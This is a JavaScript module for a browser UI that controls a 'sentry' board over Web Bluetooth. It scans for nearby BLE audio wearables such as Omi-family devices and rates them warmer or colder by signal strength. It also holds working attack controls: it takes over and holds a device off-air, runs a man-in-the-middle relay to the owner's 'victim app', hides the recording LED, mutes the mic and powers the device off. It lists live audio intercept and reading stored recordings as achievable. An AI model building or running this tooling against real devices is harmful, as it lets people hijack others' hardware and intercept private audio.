// bugged out — sentry board control. Talks to a bugged-out-sentry board over Web
// Bluetooth: live detections, warmer/colder RSSI, and buzz / take over / MITM /
// release. A module, so its names never collide with the direct reader in app.js.
// All of its DOM ids are prefixed "sy-".
const SVC = "b0dd1e55-0001-4b7a-9c3e-0f1a2b3c4d5e";
const DET = "b0dd1e55-0002-4b7a-9c3e-0f1a2b3c4d5e";
const CMD = "b0dd1e55-0003-4b7a-9c3e-0f1a2b3c4d5e";
const STA = "b0dd1e55-0004-4b7a-9c3e-0f1a2b3c4d5e";

const $ = (id) => document.getElementById(id);
const devs = new Map();           // addr -> record
const cards = new Map();          // addr -> { el, refs, stateKey } so we update in place, never rebuild mid-click
let server = null, cmdChar = null;
let targetMac = null;             // MAC of the device the board currently holds, or null
let targetMode = "scan";          // scan | held | mitm | buzz (from the status channel)
let buzzLatched = false;          // UI latch for continuous buzz on the held device

// Bare MAC from an address string (drops the " (random)"/" (public)" suffix), upper-cased.
function macOf(s){ const m = (s||"").match(/([0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5})/); return m ? m[1].toUpperCase() : null; }
// Display name of the device the board currently holds.
function heldName(){ if(!targetMac) return ""; for(const d of devs.values()) if(macOf(d.addr)===targetMac) return d.dev; return targetMac; }

function log(m){ const c=$("sy-console"); if(!c) return; c.textContent += m+"\n"; c.scrollTop=c.scrollHeight; }

// RSSI (dBm) -> warmer/colder. -35 hot, -95 cold.
function warmth(rssi){
  const t = Math.max(0, Math.min(1, (rssi + 95) / 60));  // 0 cold .. 1 hot
  const hue = 220 - 220 * t;        // 220 blue -> 0 red
  const label = t > 0.8 ? "RIGHT HERE" : t > 0.6 ? "very warm" : t > 0.4 ? "warm" : t > 0.2 ? "cool" : "cold";
  return { pct: Math.round(t*100), color: `hsl(${hue},80%,50%)`, label };
}
function esc(s){ return (s||"").replace(/[&<>"]/g, c=>({"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;"}[c])); }
// epoch seconds (0 = board clock not set yet) -> local time string.
function tstr(epoch){ return epoch ? new Date(epoch*1000).toLocaleTimeString() : "—"; }

// The board has no RTC, only uptime, so its detection log is timestamp-less until
// we tell it the time. Set the board clock to this browser's UTC clock on connect
// (cmd 0x06 + u32 LE epoch); from then on every detection carries a real wall time,
// which is what makes the log useful for correlating when a device was encountered.
function setBoardClock(){
  if(!cmdChar) return;
  const e = Math.floor(Date.now()/1000);
  const cmd = new Uint8Array([0x06, e & 0xff, (e>>8) & 0xff, (e>>16) & 0xff, (e>>24) & 0xff]);
  cmdChar.writeValue(cmd)
    .then(()=>log("board clock set to "+new Date(e*1000).toLocaleString()))
    .catch(err=>log("clock set failed: "+err));
}

// Build a card skeleton once; render() then updates its parts in place so that a
// detection arriving mid-click never destroys the button under the cursor.
function createCard(){
  const el = document.createElement("div"); el.className = "dev";
  el.innerHTML = `
    <div class="dev-top">
      <span class="dev-name"></span>
      <span class="pill bad badge" style="background:#b00020;color:#fff;display:none"></span>
      <span class="pill scope"></span>
      <span class="dev-addr"></span>
    </div>
    <div class="meter-wrap"><i></i></div>
    <div class="dev-foot"><span><span class="warmcold warm"></span> · <span class="rssi-num rssi"></span> · <span class="seen"></span></span></div>
    <div class="dev-caps caps" style="margin-top:6px;font-size:12px;opacity:.85;line-height:1.5"></div>
    <div class="dev-actions actions" style="margin-top:10px;display:flex;flex-wrap:wrap;align-items:center;gap:6px"></div>`;
  const q = s => el.querySelector(s);
  return { el, stateKey:"", refs:{
    name:q(".dev-name"), badge:q(".badge"), scope:q(".scope"), addr:q(".dev-addr"),
    meter:q(".meter-wrap > i"), warm:q(".warm"), rssi:q(".rssi"), seen:q(".seen"),
    caps:q(".caps"), actions:q(".actions") } };
}

// A string that changes only when the device's CONTROL state changes, so we know
// when (and only when) to rebuild its buttons.
function stateKey(d, s){
  if (s.otherHeld) return "other:" + heldName();
  if (s.isTarget)  return s.isMitm ? "mitm" : (isOmiFamily(d.dev) ? "held-omi:"+(buzzLatched?"on":"off") : "held-generic");
  if (s.inScope)   return "idle";
  return "static";
}

function buildActions(c, d, s){
  const a = c.refs.actions; a.innerHTML = "";
  const note = t => { const sp=document.createElement("span"); sp.textContent=t; sp.style.cssText="font-size:12px;opacity:.7"; a.appendChild(sp); };
  const mkBtn = (cls, text, onclick) => { const b=document.createElement("button"); b.className=cls; b.textContent=text; b.onclick=onclick; a.appendChild(b); };
  const epochLE = () => { const e=Math.floor(Date.now()/1000); return [e&0xff,(e>>8)&0xff,(e>>16)&0xff,(e>>24)&0xff]; };
  if (s.otherHeld) { note("unavailable — the board is holding " + heldName()); return; }
  if (s.isTarget) {
    if (s.isMitm) { note("cloned and relaying this device to its victim app."); }
    else if (isOmiFamily(d.dev)) {
      mkBtn("btn" + (buzzLatched ? " primary" : ""), buzzLatched ? "Buzzing… (stop)" : "Buzz it", () => toggleBuzz(d.addr));
      mkBtn("btn", "Kill its light", () => sendCtrl(d.addr, 0x11, [0x00], "Kill LED (ledDim 0 — hides the recording light)"));
      mkBtn("btn", "Mute its mic", () => sendCtrl(d.addr, 0x15, [0x01], "Mute mic"));
      mkBtn("btn", "Set its clock", () => sendCtrl(d.addr, 0x31, epochLE(), "Set its clock"));
      mkBtn("btn", "Power it off", () => sendCtrl(d.addr, 0x16, [0x01], "Power off"));
    } else { note("held off-air. Control writes need this model's characteristics mapped."); }
    mkBtn("btn danger", "Release", () => release());
    return;
  }
  if (s.inScope) {
    mkBtn("btn danger", "Take over", () => sendTarget(d.addr, 0x03, "Take over (hold off-air)"));
    mkBtn("btn danger", "MITM", () => sendTarget(d.addr, 0x05, "Full man-in-the-middle (mirror + clone)"));
  }
}

function render(){
  // The held device floats to the top (the one live card); the rest sort by signal.
  const list = [...devs.values()].sort((a,b)=>{
    const ah = targetMac && macOf(a.addr)===targetMac ? 1 : 0;
    const bh = targetMac && macOf(b.addr)===targetMac ? 1 : 0;
    return (bh - ah) || (b.rssi - a.rssi);
  });
  $("sy-count").textContent = list.length;
  $("sy-nearest").textContent = list.length ? list[0].rssi : "—";
  $("sy-empty").style.display = list.length ? "none" : "";
  const el = $("sy-devs");
  const seen = new Set();
  for(const d of list){
    seen.add(d.addr);
    const w = warmth(d.rssi);
    const inScope = !!(d.scope && d.scope.startsWith("in-scope"));
    const caps = capsFor(d.dev, d.scope);
    const isTarget = !!(targetMac && macOf(d.addr) === targetMac);
    const otherHeld = !!(targetMac && !isTarget);
    const isMitm = isTarget && targetMode === "mitm";
    const s = { isTarget, otherHeld, isMitm, inScope };
    let c = cards.get(d.addr);
    if (!c) { c = createCard(); cards.set(d.addr, c); }
    c.el.className = "dev" + (isTarget ? " held" : "") + (otherHeld ? " unavailable" : "");
    const r = c.refs;
    r.name.textContent = d.dev;
    r.badge.textContent = isTarget ? (isMitm ? "MITM — RELAYING" : "YOU HAVE CONTROL") : "";
    r.badge.style.display = isTarget ? "" : "none";
    r.scope.textContent = d.scope || ""; r.scope.className = "pill scope " + (inScope ? "bad" : "unk");
    r.addr.textContent = d.addr + (d.name ? (" · '" + d.name + "'") : "");
    r.meter.style.width = w.pct + "%"; r.meter.style.background = w.color;
    r.warm.textContent = w.label; r.warm.style.color = w.color;
    r.rssi.textContent = d.rssi + " dBm";
    r.seen.textContent = "seen " + d.n + "×" + (d.first ? (" · first " + tstr(d.first) + ", last " + tstr(d.last)) : "");
    r.caps.innerHTML = "<strong>Achievable:</strong> " + esc(caps.summary) + (caps.firmware ? ("<br><strong>Firmware flash:</strong> " + esc(caps.firmware)) : "");
    const sk = stateKey(d, s);
    if (c.stateKey !== sk) { buildActions(c, d, s); c.stateKey = sk; }   // rebuild buttons only on state change
    el.appendChild(c.el);   // move into sorted order (reuses the node, never destroys it)
  }
  for(const [addr, c] of cards) { if (!seen.has(addr)) { c.el.remove(); cards.delete(addr); } }
}

function onDetection(ev){
  let r; try { r = JSON.parse(new TextDecoder().decode(ev.target.value)); } catch(e){ return; }
  const rec = devs.get(r.addr) || {};
  Object.assign(rec, { dev:r.dev, addr:r.addr, name:r.name, rssi:r.rssi, scope:r.scope, n:r.n, first:r.first, last:r.last });
  devs.set(r.addr, rec);
  if (r.new) log(`${tstr(r.first)}  DETECTED ${r.dev}  ${r.addr}  ${r.rssi} dBm  (${r.scope})`);
  render();
}

// Omi-family devices share one firmware, so we know their full control surface.
function isOmiFamily(devLabel){ return /\bomi\b|friend \(basedhardware|openglass/i.test(devLabel||""); }

// What is achievable on a device, for the per-device readout. Mirrors the feature
// matrix (takeover-poc/FEATURE-MATRIX.md): generic abuse follows from scope, the
// bespoke control surface from what we have mapped. firmware = the OTA/DFU verdict.
function capsFor(dev, scope){
  const s = scope || "";
  if (s.startsWith("in-scope")) {
    if (isOmiFamily(dev)) return {
      summary: "live audio intercept · occupy / hold off-air · buzz · flash LED · mute · set clock · power off · read stored recordings · full MITM relay to a victim app",
      firmware: "blocked — OTA is MCUmgr/SMP but images are RSA-2048 signed, so no unsigned push" };
    return {
      summary: "live audio intercept · occupy / hold off-air · full MITM relay. Device-specific control writes need its own characteristics mapped first.",
      firmware: "varies — unauthenticated SMP on some open devices (e.g. Fieldy); see the feature matrix" };
  }
  if (s.includes("bonded")) return { summary: "bonded / encrypted link — detectable, but cannot be intercepted or driven.", firmware: null };
  if (s.includes("not on BLE")) return { summary: "audio does not cross a phone-facing BLE link — detectable only.", firmware: null };
  return { summary: "scope unknown — detectable; needs a scan to confirm what is reachable.", firmware: null };
}

function parseAddr(addrStr){
  const m = (addrStr||"").match(/([0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5})/);
  if(!m) return null;
  return { le: m[1].split(":").map(h=>parseInt(h,16)).reverse(),  // display is MSB-first; a.val is LE
           type: /public/i.test(addrStr) ? 0 : 1 };               // wearables use random addrs
}

// op: 0x01 buzz, 0x03 takeover(hold), 0x05 MITM. Cmd = [op, addr_type, 6 bytes LE].
// Only takeover and MITM prompt; buzz and the other control writes fire directly.
function sendTarget(addrStr, op, label){
  if(!cmdChar){ log("not connected to a sentry board"); return; }
  const needConfirm = (op === 0x03 || op === 0x05);
  if(needConfirm && !confirm(label+" "+addrStr+"?\nOnly do this on a device you own and are authorised to test.")) return;
  const a = parseAddr(addrStr);
  if(!a){ log("cannot parse address"); return; }
  const cmd = new Uint8Array([op, a.type, ...a.le]);
  cmdChar.writeValue(cmd).then(()=>log(label+" sent to "+addrStr)).catch(e=>log("cmd error: "+e));
}

// Control-write abuse: occupy the target and write one characteristic (Omi family).
// Cmd = [0x07, addr_type, 6 bytes LE, sel, ...value]. No prompt (per the demo UX).
function sendCtrl(addrStr, sel, value, label){
  if(!cmdChar){ log("not connected to a sentry board"); return; }
  const a = parseAddr(addrStr);
  if(!a){ log("cannot parse address"); return; }
  const cmd = new Uint8Array([0x07, a.type, ...a.le, sel, ...value]);
  cmdChar.writeValue(cmd).then(()=>log(label+" -> "+addrStr)).catch(e=>log("cmd error: "+e));
}
// Latching buzz: [0x01, type, 6 addr, mode] where mode 1=latch on, 2=latch off.
// The board then pulses the held device every 5s until off / release / disconnect.
function sendBuzz(addrStr, on){
  if(!cmdChar){ log("not connected to a sentry board"); return; }
  const a = parseAddr(addrStr);
  if(!a){ log("cannot parse address"); return; }
  const cmd = new Uint8Array([0x01, a.type, ...a.le, on ? 1 : 2]);
  cmdChar.writeValue(cmd).then(()=>log((on?"buzz latched on":"buzz off")+" -> "+addrStr)).catch(e=>log("cmd error: "+e));
}
function toggleBuzz(addrStr){ buzzLatched = !buzzLatched; sendBuzz(addrStr, buzzLatched); render(); }
function release(){
  if(!cmdChar){ log("not connected"); return; }
  buzzLatched = false;
  cmdChar.writeValue(new Uint8Array([0x04])).then(()=>log("release sent")).catch(e=>log("cmd error: "+e));
}
function onStatus(ev){
  let r; try { r = JSON.parse(new TextDecoder().decode(ev.target.value)); } catch(e){ return; }
  const held = r.mode && r.mode !== "scan";
  const was = targetMac;
  targetMode = r.mode || "scan";
  targetMac = held ? macOf(r.target) : null;
  if (!held) buzzLatched = false;   // lost / released the target: the latch is off
  render();   // status drives the card states (held card + dimmed others)
  const nm = heldName();
  $("sy-mode").textContent = held ? ((r.mode === "mitm" ? "MITM on " : "holding ") + (nm || r.target)) : "scanning";
  $("sy-mode").className = held ? "pill bad" : "pill good";
  if (!held && was) log("target released — if it reconnected to its own phone, we lost it");
  const clk = r.clock ? (", board clock "+tstr(r.clock)) : ", board clock unset";
  log("status: "+r.mode+(held?(" "+(nm||r.target)):"")+clk);
  if (held && targetMac !== was) {   // just became held: bring the live card into view
    const h = document.querySelector("#sy-devs .dev.held");
    if (h && h.scrollIntoView) h.scrollIntoView({ behavior:"smooth", block:"center" });
  }
}

async function connect(){
  try{
    log("requesting sentry board ...");
    const dev = await navigator.bluetooth.requestDevice({ filters:[{ services:[SVC] }], optionalServices:[SVC] });
    dev.addEventListener("gattserverdisconnected", onDisc);
    server = await dev.gatt.connect();
    const svc = await server.getPrimaryService(SVC);
    const det = await svc.getCharacteristic(DET);
    cmdChar = await svc.getCharacteristic(CMD);
    setBoardClock();   // timestamp the board's detection log to this browser's clock
    await det.startNotifications();
    det.addEventListener("characteristicvaluechanged", onDetection);
    try {
      const sta = await svc.getCharacteristic(STA);
      await sta.startNotifications();
      sta.addEventListener("characteristicvaluechanged", onStatus);
    } catch(e){ log("status channel unavailable: "+e); }
    $("sy-connState").textContent = "connected"; $("sy-connState").className = "pill good";
    $("sy-btnConnect").disabled = true; $("sy-btnDisconnect").disabled = false;
    log("connected to "+(dev.name||"sentry")+"; listening for detections");
  }catch(e){ log("connect error: "+e); }
}
function onDisc(){
  $("sy-connState").textContent="not connected"; $("sy-connState").className="pill bad";
  $("sy-btnConnect").disabled=false; $("sy-btnDisconnect").disabled=true; cmdChar=null;
  $("sy-mode").textContent="scanning"; $("sy-mode").className="pill good";
  targetMac=null; targetMode="scan"; buzzLatched=false; render();
  log("sentry disconnected");
}

if ($("sy-btnConnect")) {
  $("sy-btnConnect").onclick = connect;
  $("sy-btnDisconnect").onclick = ()=>{ if(server&&server.connected) server.disconnect(); };
  if(!navigator.bluetooth){ $("sy-btnConnect").disabled=true; log("Web Bluetooth not available in this browser. Use desktop Chrome/Edge or Chrome on Android."); }
}
